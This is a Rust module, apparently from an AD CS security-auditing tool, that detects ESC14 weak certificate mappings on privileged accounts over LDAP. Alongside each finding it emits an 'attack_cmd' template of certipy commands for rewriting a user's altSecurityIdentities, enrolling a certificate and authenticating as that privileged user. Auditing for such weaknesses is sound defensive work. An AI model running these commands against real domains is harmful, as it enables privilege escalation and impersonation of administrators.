use super::*;

/// ESC14: Detect explicit altSecurityIdentities mapping paths.
/// If any user object has altSecurityIdentities set, attackers with GenericWrite
/// can overwrite it to map their cert - allowing auth as that user.
pub(super) async fn check_esc14(
    ldap: &mut LdapClient,
    domain: &str,
    _dc: &str,
    cas: &[CertAuthorityInfo],
    findings: &mut Vec<EscFinding>,
    out: &Output,
) {
    if cas.is_empty() {
        return;
    }

    // Check for privileged accounts with altSecurityIdentities set
    let entries = match ldap
        .search(
            "(&(objectCategory=person)(objectClass=user)(altSecurityIdentities=*))",
            vec![
                "sAMAccountName",
                "altSecurityIdentities",
                "memberOf",
                "adminCount",
            ],
        )
        .await
    {
        Ok(e) if !e.is_empty() => e,
        _ => return,
    };

    for e in &entries {
        let sam = attr_first(e, "sAMAccountName").unwrap_or_default();
        let admin_count = attr_first(e, "adminCount").as_deref() == Some("1");
        let member_of = attr_all(e, "memberOf");
        let is_priv = admin_count
            || member_of.iter().any(|g| {
                let g_up = g.to_uppercase();
                g_up.contains("DOMAIN ADMINS")
                    || g_up.contains("ENTERPRISE ADMINS")
                    || g_up.contains("SCHEMA ADMINS")
                    || g_up.contains("BACKUP OPERATORS")
            });

        // A strong explicit mapping (by key hash or issuer+serial) is not ESC14.
        // Only a WEAK mapping - subject-only, issuer+subject, or RFC822 email - is
        // spoofable and therefore a finding. Merely having the attribute is not.
        let has_weak_mapping = attr_all(e, "altSecurityIdentities").iter().any(|m| {
            let m_up = m.to_uppercase();
            m_up.contains("<S>") // subject (incl. issuer+subject X509:<I>...<S>...)
                || m_up.starts_with("X509:<RFC822>")
                || m_up.contains("<RFC822>")
        });

        if is_priv && has_weak_mapping {
            let finding = EscFinding {
                esc: "ESC14".into(),
                template: "*".into(),
                ca: cas.first().map(|c| c.name.clone()),
                severity: "HIGH",
                description: format!(
                    "Privileged user '{}' has a WEAK explicit certificate mapping (subject/issuer-subject/RFC822) in altSecurityIdentities - spoofable, and GenericWrite on the account enables cert-to-identity abuse",
                    sam
                ),
                attack_cmd: Some(format!(
                    "# With GenericWrite on '{sam}': update altSecurityIdentities to map your cert\n\
                     # Then enroll a cert and authenticate via PKINIT/Schannel\n\
                     certipy account update -u attacker@{domain} -p pass -user {sam} -upn attacker@{domain}\n\
                     certipy req -u attacker@{domain} -p pass -ca '<CA>' -template User\n\
                     certipy auth -pfx attacker.pfx -dc-ip <DC_IP>",
                    sam = sam, domain = domain
                )),
            };
            out.warn(&format!(
                "[ESC14] Privileged account '{}' has altSecurityIdentities",
                sam
            ));
            findings.push(finding);
        }
    }
}
